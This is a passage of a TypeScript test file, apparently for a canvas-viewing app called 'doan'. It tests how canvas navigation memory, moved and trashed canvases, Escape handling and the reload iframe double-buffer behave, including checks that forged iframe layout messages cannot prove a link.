    try {
      h.controller.openCanvas("/repo", h.other, { frame: "proposed" });
      h.layout({ href: h.other.url, frames: unmeasured, viewport: 0, height: 0 });
      h.controller.openCanvas("/repo", h.other, { frame: id });
      h.layout({ href: h.other.url, frames, height: 987 });
      expect(h.state().currentFrame).toBe(id === "last" ? 2 : 0);
    } finally { h.controller.dispose(); }
  });
});

it("keeps a picked frame through a live reload of the same canvas before its first layout", () => {
  const h = selectionHarness();
  try {
    const found = vi.fn();
    h.controller.openCanvas("/repo", h.other, { frame: "hero" }, { found });
    h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [h.row, h.other] }]);
    expect(found).not.toHaveBeenCalled();
    h.layout({ href: h.other.url });
    expect(h.state().currentFrame).toBe(1);
    expect(found).toHaveBeenCalledExactlyOnceWith(true);
    const missing = vi.fn();
    h.controller.openCanvas("/repo", h.row, { frame: "hero" }, { found: missing });
    const { width: _width, ...noWidth } = h.row;
    h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 2, canvases: [noWidth, h.other] }]);
    expect(missing).toHaveBeenCalledExactlyOnceWith(false);
  } finally { h.controller.dispose(); }
});

it("forgets navigation memory when a project is removed and added again", () => {
  const h = selectionHarness();
  try {
    const original: FolderEntry = { path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, h.other] };
    const other: FolderEntry = { path: "/other", kind: "list", servedRev: 0, canvases: [] };
    h.controller.updateEntries([original, other]);
    h.controller.openWorkspace("/other", () => {});
    h.controller.openWorkspace("/repo", () => {});
    expect(h.state().open.canvas).toBe(h.row.path);
    h.controller.updateEntries([other]);
    h.controller.updateEntries([original, other]);
    h.controller.openWorkspace("/repo", () => {});
    expect(h.state().open).toBeNull();
  } finally { h.controller.dispose(); }
});

// An auto-registered worktree reads as `loading` after a restart and App hides it; hidden is not
// removed, so its remembered canvas stays while main still lists it.
it("keeps the memory of a root hidden from the shown list while main still lists it", () => {
  const h = selectionHarness();
  try {
    const repo: FolderEntry = { path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, h.other] };
    const other: FolderEntry = { path: "/other", kind: "list", servedRev: 0, canvases: [] };
    const view = { scale: 0.5, x: 12, y: -40 };
    h.controller.remember("/repo", { canvas: h.other.path, view });
    h.controller.updateEntries([other], [other, { path: "/repo", kind: "loading", autoRegistered: true }]);
    h.controller.updateEntries([other, repo]);
    expect(h.controller.memory()["/repo"]).toEqual({ canvas: h.other.path, view });
    h.controller.openWorkspace("/repo", () => {});
    expect(h.state().open.canvas).toBe(h.other.path);
  } finally { h.controller.dispose(); }
});

it("reports the open canvas leaving its folder's list, but not a closed project", () => {
  const h = selectionHarness();
  try {
    const removed = vi.fn();
    h.controller.canvasRemoved = removed;
    h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [h.other] }]);
    expect(removed).toHaveBeenCalledWith({ folder: "/repo", row: expect.objectContaining({ path: h.row.path }), duplicates: null });
    expect(h.state().open).toBeNull();
    h.controller.openCanvas("/repo", h.other);
    h.controller.updateEntries([]);
    expect(removed).toHaveBeenCalledTimes(1);
  } finally { h.controller.dispose(); }
});

it("persisted per-root memory reopens its canvas with its view, fills only what is empty, and null forgets it", () => {
  const h = selectionHarness();
  try {
    const other: FolderEntry = { path: "/other", kind: "list", servedRev: 0, canvases: [] };
    h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, h.other] }, other]);
    h.controller.settleFit();
    h.controller.openWorkspace("/other", () => {});
    const left = h.controller.memory()["/repo"];
    expect(h.controller.memory()).toEqual({ "/repo": { canvas: h.row.path, view: expect.objectContaining({ scale: expect.any(Number) }) } });
    const view = { scale: 0.5, x: 12, y: -40 };
    // A late restore does not replace the canvas the person left.
    h.controller.remember("/repo", { canvas: h.other.path, view });
    expect(h.controller.memory()["/repo"]).toEqual(left);
    h.controller.remember("/repo", null);
    h.controller.remember("/repo", { canvas: h.other.path, view });
    h.controller.openWorkspace("/repo", () => {});
    expect(h.state().open.canvas).toBe(h.other.path);
    expect(h.controller.currentView()).toEqual(view);
    h.controller.remember("/other", null);
    expect(Object.keys(h.controller.memory())).toEqual(["/repo"]);
  } finally { h.controller.dispose(); }
});

it("does not diagnose missing markup when the board width could not be read", () => {
  const h = loadedController();
  try {
    const { width, ...row } = h.row;
    h.controller.updateEntries([{ kind: "list", path: "/repo", servedRev: 1, canvases: [row] }]);
    expect(h.changed.mock.lastCall?.[0].message).toBe("Couldn’t read a valid board width. Run doan check in a terminal to diagnose the canvas.");
    // App draws this heading in bold and the rest after it, so the message starts with the shared heading.
    expect(h.changed.mock.lastCall?.[0].message.startsWith(`${NO_WIDTH_HEADING} `)).toBe(true);
  } finally { h.controller.dispose(); }
});

it("reports a non-list Added Open target immediately or after loading", () => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    const problem: FolderEntry = { kind: "uninitialized", path: "/added" };
    const entered = vi.fn(), unavailable = vi.fn();
    h.controller.updateEntries([repo, problem]);
    h.controller.openWorkspace("/added", entered, false, unavailable);
    expect(unavailable).toHaveBeenCalledExactlyOnceWith(problem);
    unavailable.mockClear();
    h.controller.updateEntries([repo, { kind: "loading", path: "/added" }]);
    h.controller.openWorkspace("/added", entered, false, unavailable);
    expect(unavailable).not.toHaveBeenCalled();
    h.controller.updateEntries([repo, problem]);
    expect(unavailable).toHaveBeenCalledExactlyOnceWith(problem);
    expect(entered).not.toHaveBeenCalled();
    expect(h.changed.mock.lastCall?.[0].open?.folder).toBe("/repo");
  } finally { h.controller.dispose(); }
});

it("does not apply Added Open recovery after a newer navigation", () => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    const unavailable = vi.fn();
    h.controller.updateEntries([repo, { kind: "loading", path: "/added" }]);
    h.controller.openWorkspace("/added", vi.fn(), false, unavailable);
    h.controller.showOverview();
    h.controller.updateEntries([repo, { kind: "uninitialized", path: "/added" }]);
    expect(unavailable).not.toHaveBeenCalled();
  } finally { h.controller.dispose(); }
});

it("reports a canvas that left the list before it opens, and keeps the open one", () => {
  const h = loadedController();
  try {
    const target = { ...h.row, path: ".doan/canvases/next.html", url: "http://localhost/next.html" };
    h.controller.updateEntries([{ kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] }]);
    const unavailable = vi.fn(), opened = vi.fn();
    h.controller.openCanvas("/repo", target, undefined, { unavailable, opened });
    expect(unavailable).toHaveBeenCalledExactlyOnceWith({ kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] });
    expect(opened).not.toHaveBeenCalled();
    expect(h.changed.mock.lastCall?.[0].open?.canvas).toBe(h.row.path);
  } finally { h.controller.dispose(); }
});

it("leaving the workspace supersedes a waiting Added recovery", () => {
  const h = loadedController();
  try {
    const repo: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    h.controller.updateEntries([repo, { path: "/added", kind: "loading" }]);
    const unavailable = vi.fn();
    h.controller.openWorkspace("/added", vi.fn(), false, unavailable);
    h.controller.setWorkspaceActive(false);
    h.controller.updateEntries([repo, { path: "/added", kind: "uninitialized" }]);
    expect(unavailable).not.toHaveBeenCalled();
  } finally { h.controller.dispose(); }
});


it.each(["id", "url"])("reports a %s that changed while its workspace was read, without opening it", field => {
  const h = loadedController();
  try {
    const source: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    const row = { ...h.row, id: "original" };
    const target: FolderEntry = { kind: "list", path: "/target", servedRev: 0, canvases: [row] };
    h.controller.updateEntries([source, { kind: "loading", path: "/target" }]);
    const messages: string[] = [];
    const unavailable = (entry: FolderEntry | undefined) => messages.push(unavailableCanvasMessage(entry, row.path, "target"));
    h.controller.openWorkspace("/target", root => h.controller.openCanvas(root, row, undefined, { unavailable }), false, unavailable);
    expect(messages).toEqual([]);
    h.controller.updateEntries([source, { ...target, canvases: [{ ...row, [field]: "changed" }] }]);
    expect(messages).toEqual(["Canvas changed while opening. Choose it again from the sidebar or Quick Open."]);
    expect(h.changed.mock.lastCall?.[0].open).toBeNull();
  } finally { h.controller.dispose(); }
});

it.each(["cliError", "missing-path", "removed"])("passes the consumed %s entry to the waiting Open callback before returning", kind => {
  const h = loadedController();
  try {
    const source: FolderEntry = { kind: "list", path: "/repo", servedRev: 0, canvases: [h.row] };
    const target: FolderEntry = { kind: "list", path: "/target", servedRev: 0, canvases: [h.row] };
    h.controller.updateEntries([source, { kind: "loading", path: "/target" }]);
    const unavailable = vi.fn();
    h.controller.openWorkspace("/target", root => h.controller.openCanvas(root, h.row, undefined, { unavailable }), false, unavailable);
    expect(unavailable).not.toHaveBeenCalled();
    const latest: FolderEntry | undefined = kind === "removed" ? undefined : kind === "missing-path" ? { ...target, canvases: [] } : { kind: "cliError", path: "/target", reason: "failed" };
    h.controller.updateEntries(latest ? [source, latest] : [source]);
    expect(unavailable).toHaveBeenCalledExactlyOnceWith(latest);
  } finally { h.controller.dispose(); }
});

describe("a canvas moved with the same id", () => {
  afterEach(() => vi.unstubAllGlobals());
  function movedHarness() {
    const h = selectionHarness();
    const moved = { ...h.row, path: ".doan/canvases/flows/a.html", url: "http://localhost/t/k/f/.doan/canvases/flows/a.html" };
    const removed = vi.fn(), followed = vi.fn();
    h.controller.canvasRemoved = removed;
    h.controller.canvasMoved = followed;
    const list = (...canvases: object[]) => [{ path: "/repo", kind: "list" as const, servedRev: 0, canvases }] as FolderEntry[];
    return { ...h, moved, removed, followed, list };
  }

  it("keeps the canvas open at its new path with the view, and finds the selection again there", () => {
    const h = movedHarness();
    try {
      h.select(1);
      h.controller.wheel({ dx: 30, dy: 40, ctrl: false, meta: false, deltaMode: 0 }, { x: 0, y: 0 });
      const transform = h.board.style.transform, old = h.current();
      h.controller.updateEntries(h.list(h.moved, h.other));
      expect(h.current()).not.toBe(old);
      expect(h.board.style.transform).toBe(transform);
      expect(h.state()).toMatchObject({ open: { folder: "/repo", canvas: h.moved.path, row: h.moved }, shown: h.moved.path, status: null });
      expect(h.removed).not.toHaveBeenCalled();
      expect(h.followed).toHaveBeenCalledExactlyOnceWith({ folder: "/repo", from: h.row.path, row: h.moved });
      // While the new document is asked for the anchor, main already has the new path with the old selectors.
      expect(h.send).toHaveBeenLastCalledWith([{ root: "/repo", canvas: { path: h.moved.path, id: "a" }, frame: { id: "hero" }, element: h.target.element }]);
      h.layout({ href: h.moved.url });
      expect(h.current().contentWindow.postMessage).toHaveBeenCalledWith({ type: "select-anchor", seq: 1, anchors: [{ doanId: "cta", selector: '[data-doan-id="cta"]' }] }, "*");
      h.select(1, { href: h.moved.url });
      expect(h.state()).toMatchObject({ notice: "" });
      expect(h.state().selection).toMatchObject({ element: h.target.element });
      expect(h.board.style.transform).toBe(transform);
      const frames = h.frames.length;
      h.controller.openCanvas("/repo", h.moved);
      expect(h.frames).toHaveLength(frames);
    } finally { h.controller.dispose(); }
  });

  it("keeps an active find across a canvas move (same ID) and ends it when the ID at the shown path changes", () => {
    const h = movedHarness();
    try {
      const views: Array<{ query: string | null }> = [];
      h.controller.onFind(view => views.push({ query: view.query }));
      h.controller.find("Pay", { x: 0, y: 0, width: 800, height: 600 });
      expect(h.controller.findView().query).toBe("Pay");
      // Moving the same canvas to another path keeps the find active and re-runs it on the moved document.
      h.controller.updateEntries(h.list(h.moved, h.other));
      expect(h.controller.findView().query).toBe("Pay");
      h.layout({ href: h.moved.url, document: "moved-doc" });
      expect(h.current().contentWindow.postMessage.mock.calls.some(c => c[0].type === "find" && c[0].query === "Pay")).toBe(true);
      // Changing the ID at the shown path ends the find.
      h.controller.updateEntries(h.list({ ...h.moved, id: "different-id", rev: 9 }, h.other));
      expect(h.controller.findView().query).toBeNull();
      expect(views.at(-1)).toEqual({ query: null });
    } finally { h.controller.dispose(); }
  });

  it("shows the selection-lost notice when the moved document no longer has the anchor", () => {
    const h = movedHarness();
    try {
      h.select(1);
      h.controller.updateEntries(h.list(h.moved, h.other));
      h.layout({ href: h.moved.url });
      h.select(1, { href: h.moved.url, target: null });
      expect(h.state()).toMatchObject({ selection: null, notice: SELECTION_LOST });
    } finally { h.controller.dispose(); }
  });

  it("reloads once when the rename and a content change arrive in one update", () => {
    const h = movedHarness();
    try {
      const frames = h.frames.length;
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 3, canvases: [{ ...h.moved, rev: 4 }, h.other] }]);
      expect(h.frames).toHaveLength(frames + 1);
      expect(h.followed).toHaveBeenCalledOnce();
    } finally { h.controller.dispose(); }
  });

  it("closes with the duplicate count when several canvases now use the id", () => {
    const h = movedHarness();
    try {
      h.select(1);
      h.controller.updateEntries(h.list(h.moved, { ...h.moved, path: ".doan/canvases/copy.html", url: "http://localhost/t/k/f/.doan/canvases/copy.html" }, h.other));
      expect(h.removed).toHaveBeenCalledExactlyOnceWith({ folder: "/repo", row: h.row, duplicates: 2 });
      expect(h.followed).not.toHaveBeenCalled();
      expect(h.state()).toMatchObject({ open: null, selection: null, status: "missing" });
    } finally { h.controller.dispose(); }
  });

  it("clears the selection when another canvas id now sits at the same path", () => {
    const h = movedHarness();
    try {
      h.select(1);
      const old = h.current();
      h.controller.updateEntries(h.list({ ...h.row, id: "replaced" }, h.other));
      expect(h.current()).not.toBe(old);
      expect(h.state()).toMatchObject({ selection: null, notice: "", open: { canvas: h.row.path, row: { id: "replaced" } } });
      expect(h.send).toHaveBeenLastCalledWith([]);
      expect(h.followed).not.toHaveBeenCalled();
      expect(h.removed).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });
});

describe("a canvas moved to the Trash", () => {
  afterEach(() => vi.unstubAllGlobals());
  function trashHarness() {
    const h = selectionHarness();
    const twin = { ...h.row, path: ".doan/canvases/twin.html", url: "http://localhost/t/k/f/.doan/canvases/twin.html" };
    const removed = vi.fn(), followed = vi.fn();
    h.controller.canvasRemoved = removed;
    h.controller.canvasMoved = followed;
    const list = (...canvases: object[]) => [{ path: "/repo", kind: "list" as const, servedRev: 0, canvases }] as FolderEntry[];
    return { ...h, twin, removed, followed, list };
  }

  it("closes the open canvas as trashed, not removed or moved, while another canvas shares its id", () => {
    const h = trashHarness();
    try {
      h.controller.updateEntries(h.list(h.row, h.twin, h.other));
      h.controller.trash.begin("/repo", h.row.path);
      h.controller.updateEntries(h.list(h.twin, h.other));
      expect(h.followed).not.toHaveBeenCalled();
      expect(h.removed).not.toHaveBeenCalled();
      expect(h.state()).toMatchObject({ open: null, selection: null });
      expect(h.controller.trash.has("/repo", h.row.path)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("sweeps a mark for a canvas that was not open", () => {
    const h = trashHarness();
    try {
      h.controller.trash.begin("/repo", h.other.path);
      h.controller.updateEntries(h.list(h.row));
      expect(h.controller.trash.has("/repo", h.other.path)).toBe(false);
      expect(h.state()).toMatchObject({ open: { canvas: h.row.path } });
    } finally { h.controller.dispose(); }
  });

  it("follows the twin again once a refused reply lifted the mark", () => {
    const h = trashHarness();
    try {
      h.controller.updateEntries(h.list(h.row, h.twin, h.other));
      h.controller.trash.settle(h.controller.trash.begin("/repo", h.row.path), "refused");
      h.controller.updateEntries(h.list(h.twin, h.other));
      expect(h.followed).toHaveBeenCalledOnce();
    } finally { h.controller.dispose(); }
  });
});

describe("Escape and a blank click without a selection (L-17)", () => {
  afterEach(() => vi.unstubAllGlobals());
  const escapeKey = () => Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape" });
  function waiting(h: ReturnType<typeof selectionHarness>) {
    const entered = vi.fn();
    const repo: FolderEntry = { path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, h.other] };
    h.controller.updateEntries([repo, { path: "/added", kind: "loading" }]);
    h.controller.openWorkspace("/added", entered);
    return { entered, listed: () => h.controller.updateEntries([repo, { path: "/added", kind: "list", servedRev: 0, canvases: [] }]) };
  }

  it("does not prevent Escape, and still cancels a waiting Open", () => {
    const h = selectionHarness();
    try {
      const open = waiting(h);
      const event = escapeKey();
      h.host.dispatchEvent(event);
      expect(event.defaultPrevented).toBe(false);
      open.listed();
      expect(open.entered).not.toHaveBeenCalled();
      expect(h.state().open.canvas).toBe(h.row.path);
    } finally { h.controller.dispose(); }
  });

  it("an Escape forwarded from the canvas and a blank margin click cancel a waiting Open too", () => {
    for (const act of [(h: ReturnType<typeof selectionHarness>) => h.receive({ type: "key", seq: 0, key: "Escape" }),
      (h: ReturnType<typeof selectionHarness>) => h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }))]) {
      const h = selectionHarness();
      try {
        const open = waiting(h);
        act(h);
        open.listed();
        expect(open.entered).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    }
  });

  // The new document's clicks count from seq 1, so a clear the loading iframe never hears must not move the app's seq.
  it("sends no clear to the loading canvas, so the reloaded document's first click selects", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.command("reload");
      h.host.dispatchEvent(escapeKey());
      h.controller.selectFrame(1, "hero");
      expect(h.current().contentWindow.postMessage.mock.calls.map(c => c[0]).filter(m => m.type === "clear" || m.type === "pick-frame")).toEqual([]);
      h.layout({ document: "doc2" });
      const picked = h.current().contentWindow.postMessage.mock.calls.map(c => c[0]).filter(m => m.type === "pick-frame");
      h.select(picked.length + 1);
      expect(h.state().selection).toMatchObject({ tag: "span" });
    } finally { h.controller.dispose(); }
  });

  it("clears a selection the reloaded canvas looks for at once", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.command("reload");
      const event = escapeKey();
      h.host.dispatchEvent(event);
      expect(event.defaultPrevented).toBe(false);
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });
});

describe("layout height without animation frames (150 px reload stall)", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });

  it("asks a document whose first layout was measured before it had a viewport to measure again", () => {
    vi.useFakeTimers();
    const h = selectionHarness();
    const measures = () => h.current().contentWindow.postMessage.mock.calls.map(call => call[0]).filter(message => message.type === "measure");
    try {
      h.controller.command("reload");
      h.layout({ document: "two", viewport: 0, height: 0 });
      expect(h.current().style).toMatchObject({ height: "150px" });
      h.current().contentWindow.postMessage.mockClear();
      vi.advanceTimersByTime(50);
      expect(measures()).toEqual([{ type: "measure" }]);
      h.layout({ document: "two", viewport: 150, height: 2600 });
      expect(h.current().style).toMatchObject({ height: "2600px" });
      h.current().contentWindow.postMessage.mockClear();
      vi.advanceTimersByTime(50);
      h.layout({ document: "two", viewport: 2600, height: 2600 });
      vi.advanceTimersByTime(1000);
      expect(measures()).toEqual([{ type: "measure" }]);
    } finally { h.controller.dispose(); }
  });
});

// A new iframe element has no surface for Chromium to hold, so the shown one stays, inert, until the new height settles.
describe("reload double buffer", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });

  type H = ReturnType<typeof selectionHarness>;
  // A canvas shown at `height`: its first layout at the initial viewport, the one that confirms the height, and the hold.
  const settle = (h: H, height: number, over: Record<string, unknown> = {}) => {
    h.layout({ height, ...over });
    h.layout({ height, viewport: height, ...over });
    vi.advanceTimersByTime(RELOAD_HOLD_MS);
  };
  const shown = () => { vi.useFakeTimers(); const h = selectionHarness(); settle(h, 900, { document: "one" }); return h; };
  const rightClick = (h: H) => {
    const down = Object.assign(new Event("pointerdown"), { button: 2, ctrlKey: false, shiftKey: false });
    Object.defineProperty(down, "target", { value: h.viewport });
    h.host.dispatchEvent(down);
    h.viewport.dispatchEvent(new Event("contextmenu"));
  };

  it("keeps the shown iframe in place and inert under the new inert one until a hold after the new height settles", () => {
    const h = shown();
    try {
      const old = h.current();
      h.controller.command("reload");
      const next = h.current();
      expect(next).not.toBe(old);
      expect(h.boardFrames).toEqual([next, old]);
      expect(old.remove).not.toHaveBeenCalled();
      expect(old).toMatchObject({ inert: true, className: "outgoing", style: { height: "900px" } });
      expect(next).toMatchObject({ inert: true, className: "", style: { height: "150px" } });
      expect(h.state().status).toBeNull();
      h.layout({ document: "two", height: 900 });
      expect(next.style.height).toBe("900px");
      expect(h.boardFrames).toEqual([next, old]);
      expect(next.inert).toBe(true);
      h.layout({ document: "two", height: 900, viewport: 900 });
      vi.advanceTimersByTime(RELOAD_HOLD_MS - 1);
      expect(h.boardFrames).toEqual([next, old]);
      vi.advanceTimersByTime(1);
      expect(h.boardFrames).toEqual([next]);
      expect(next.inert).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("takes messages only from the new iframe while the old one stays", () => {
    const h = shown();
    try {
      const old = h.current();
      h.controller.command("reload");
      h.receive({ type: "layout", document: "one", height: 4000, viewport: 900, frames: [], truncated: false }, old);
      h.receive({ type: "select", seq: 1, targets: [h.target] }, old);
      expect(h.current().style.height).toBe("150px");
      expect(h.state().selection).toBeNull();
      expect(h.boardFrames).toEqual([h.current(), old]);
    } finally { h.controller.dispose(); }
  });

  // ARCHITECTURE §3 'Untrusted messages': main's frame report is window-wide, so during the hold the outgoing iframe's
  // own navigation to a sibling must not prove that sibling for a layout the new iframe forges.
  it("a linked layout from the new iframe stays unproven while the outgoing one holds, and after the swap until main reports", () => {
    const h = shown();
    const visited = vi.fn();
    h.controller.linkedCanvas = visited;
    const forged = () => h.receive({ type: "layout", href: h.other.url, document: "forged", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
    try {
      h.controller.command("reload");
      const next = h.current();
      h.receive({ type: "layout", document: "two", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
      expect(h.boardFrames).toHaveLength(2);
      // The outgoing iframe navigates itself to the sibling: main sees both URLs among the window's canvas iframes.
      h.reportFrames([h.row.url, h.other.url]);
      forged();
      expect(h.state().open.canvas).toBe(h.row.path);
      expect(h.state().shown).toBeNull();
      expect(h.state().unlisted).toBe(true);
      expect(visited).not.toHaveBeenCalled();
      vi.advanceTimersByTime(RELOAD_SWAP_MS);
      expect(h.boardFrames).toEqual([next]);
      // Main's report from before the swap still names the removed iframe's sibling.
      forged();
      expect(h.state().open.canvas).toBe(h.row.path);
      h.reportFrames([h.row.url]);
      expect(h.state().open.canvas).toBe(h.row.path);
      expect(h.state().unlisted).toBe(true);
      expect(visited).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  // Main's report is async IPC: one sent before the swap can arrive after it, and must still prove nothing.
  it("a report listing two canvas iframes proves no link, even when it arrives after the swap", () => {
    const h = shown();
    const visited = vi.fn();
    h.controller.linkedCanvas = visited;
    try {
      h.controller.command("reload");
      h.receive({ type: "layout", document: "two", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
      h.receive({ type: "layout", href: h.other.url, document: "forged", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
      vi.advanceTimersByTime(RELOAD_SWAP_MS);
      expect(h.boardFrames).toHaveLength(1);
      h.reportFrames([h.row.url, h.other.url]);
      expect(h.state().open.canvas).toBe(h.row.path);
      expect(h.state().unlisted).toBe(true);
      h.reportFrames([h.row.url]);
      expect(h.state().open.canvas).toBe(h.row.path);
      expect(visited).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  // A same-document navigation (a hash change) takes an iframe out of main's committed frames while its document lives,
  // so a one-frame report during the hold can name only the outgoing iframe's own navigation.
  it("a one-frame report during the hold proves no link", () => {
    const h = shown();
    try {
      h.controller.command("reload");
      h.receive({ type: "layout", document: "two", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
      h.reportFrames([h.other.url]);
      h.receive({ type: "layout", href: h.other.url, document: "forged", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
      expect(h.boardFrames).toHaveLength(2);
      expect(h.state().open.canvas).toBe(h.row.path);
      expect(h.state().unlisted).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("a real link the new iframe makes during the hold completes from main's report after the swap", () => {
    const h = shown();
    const visited = vi.fn();
    h.controller.linkedCanvas = visited;
    try {
      h.controller.command("reload");
      h.receive({ type: "layout", document: "two", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
      h.reportFrames([h.row.url, h.other.url]);
      h.receive({ type: "layout", href: h.other.url, document: "b1", height: 900, viewport: 900, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }], truncated: false });
      expect(h.state().open.canvas).toBe(h.row.path);
      vi.advanceTimersByTime(RELOAD_SWAP_MS);
      h.reportFrames([h.other.url]);
      expect(h.state().open.canvas).toBe(h.other.path);
      expect(h.state().shown).toBe(h.other.path);
      expect(visited).toHaveBeenCalledExactlyOnceWith("/repo");
    } finally { h.controller.dispose(); }
  });

  it("swaps once the cap after the first layout passes when the height never settles", () => {
    vi.useFakeTimers();
    const h = shown();
    try {
      h.controller.command("reload");
      const next = h.current();
      h.layout({ document: "two", height: 900 });
      vi.advanceTimersByTime(RELOAD_SWAP_MS / 2);
      // A later unsettled layout does not restart the cap.
      h.layout({ document: "two", height: 1200, viewport: 900 });
      vi.advanceTimersByTime(RELOAD_SWAP_MS / 2 - 1);
      expect(h.boardFrames).toHaveLength(2);
      vi.advanceTimersByTime(1);
      expect(h.boardFrames).toEqual([next]);
      expect(next.inert).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // A settled layout comes before the new surface at that height is drawn (blank at CPU x4 in the real app).
  it("another height during the hold starts it again from that height's settled layout", () => {
    const h = shown();
    try {
      h.controller.command("reload");
      const next = h.current();
      h.layout({ document: "two", height: 900 });
      h.layout({ document: "two", height: 900, viewport: 900 });
      vi.advanceTimersByTime(RELOAD_HOLD_MS / 2);
      h.layout({ document: "two", height: 1200, viewport: 900 });
      vi.advanceTimersByTime(RELOAD_HOLD_MS);
      expect(h.boardFrames).toHaveLength(2);
      h.layout({ document: "two", height: 1200, viewport: 1200 });
      // A repeated settled layout does not push the swap back.
      vi.advanceTimersByTime(RELOAD_HOLD_MS / 2);
      h.layout({ document: "two", height: 1200, viewport: 1200 });
      vi.advanceTimersByTime(RELOAD_HOLD_MS / 2);
      expect(h.boardFrames).toEqual([next]);
    } finally { h.controller.dispose(); }
  });

  it("drops the old iframe when the new document never lays out and the canvas fails", () => {
    vi.useFakeTimers();
    const h = shown();
    try {
      const old = h.current();
      h.controller.command("reload");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      expect(h.state().status).toBe("failed");
      expect(h.boardFrames).toEqual([h.current()]);
      expect(old.remove).toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("opening another canvas drops every iframe at once, mid-reload or not", () => {
    const h = shown();
    try {
      const old = h.current();
      h.controller.command("reload");
      h.controller.openCanvas("/repo", h.other);
      expect(h.boardFrames).toEqual([h.current()]);
      expect(h.boardFrames).not.toContain(old);
      settle(h, 900, { href: h.other.url, document: "three" });
      h.controller.openCanvas("/repo", h.row);
      expect(h.boardFrames).toEqual([h.current()]);
      expect(h.current().inert).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("keeps no old iframe when nothing was shown: a reload after a failure or before the first layout", () => {
    vi.useFakeTimers();
    const h = shown();
    try {
      h.controller.command("reload");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      h.controller.command("reload");
      expect(h.boardFrames).toEqual([h.current()]);
      expect(h.current()).toMatchObject({ inert: false, className: "" });
      h.controller.openCanvas("/repo", h.other);
      h.controller.command("reload");
      expect(h.boardFrames).toEqual([h.current()]);
      expect(h.current()).toMatchObject({ inert: false, className: "" });
    } finally { h.controller.dispose(); }
  });

  it("reloads in a row keep only the first shown iframe and leave no middle one behind", () => {
    const h = shown();
    try {
      const old = h.current();
      h.controller.command("reload");
      h.controller.command("reload");
      h.layout({ document: "two", height: 900 });
      h.controller.command("reload");
      const last = h.current();
      expect(h.boardFrames).toEqual([last, old]);
      expect(old).toMatchObject({ inert: true, className: "outgoing" });
      settle(h, 900, { document: "four" });
      expect(h.boardFrames).toEqual([last]);
    } finally { h.controller.dispose(); }
  });

  // A write burst: the replaced document's hold or cap must not drop the old iframe under the next one at 150 px.
  it("a reload mid-hold or mid-cap restarts both for the next document", () => {
    const h = shown();
    try {
      const old = h.current();
      h.controller.command("reload");
      h.layout({ document: "two", height: 900 });
      h.layout({ document: "two", height: 900, viewport: 900 });
      h.controller.command("reload");
      vi.advanceTimersByTime(RELOAD_SWAP_MS);
      expect(h.boardFrames).toEqual([h.current(), old]);
      h.layout({ document: "three", height: 900 });
      vi.advanceTimersByTime(RELOAD_SWAP_MS / 2);
      h.controller.command("reload");
      vi.advanceTimersByTime(RELOAD_SWAP_MS / 2);
      expect(h.boardFrames).toEqual([h.current(), old]);
      settle(h, 900, { document: "four" });
      expect(h.boardFrames).toEqual([h.current()]);
    } finally { h.controller.dispose(); }
  });

  // Hand reaches the canvas only by messages, so `inert` alone does not keep it out of the new document.
  it("Hand asks neither document about text while the old iframe stays: a press pans at once and hover asks nothing", () => {
    const h = shown();
    const layerEvent = (type: string, over: Record<string, unknown>) => h.layer.dispatchEvent(Object.assign(new Event(type, { cancelable: true }), { button: 0, buttons: 1, pointerId: 1, clientX: 0, clientY: 0, ...over }));
    const asked = () => h.frames.flatMap(frame => frame.contentWindow.postMessage.mock.calls.map(call => (call[0] as { type: string }).type)).filter(type => type === "text-press" || type === "text-at" || type === "text-move");
    try {
      h.controller.setTool("hand");
      h.controller.command("reload");
      h.layout({ document: "two", height: 900 });
      h.layout({ document: "two", height: 900, viewport: 900 });
      for (const frame of h.frames) frame.contentWindow.postMessage.mockClear();
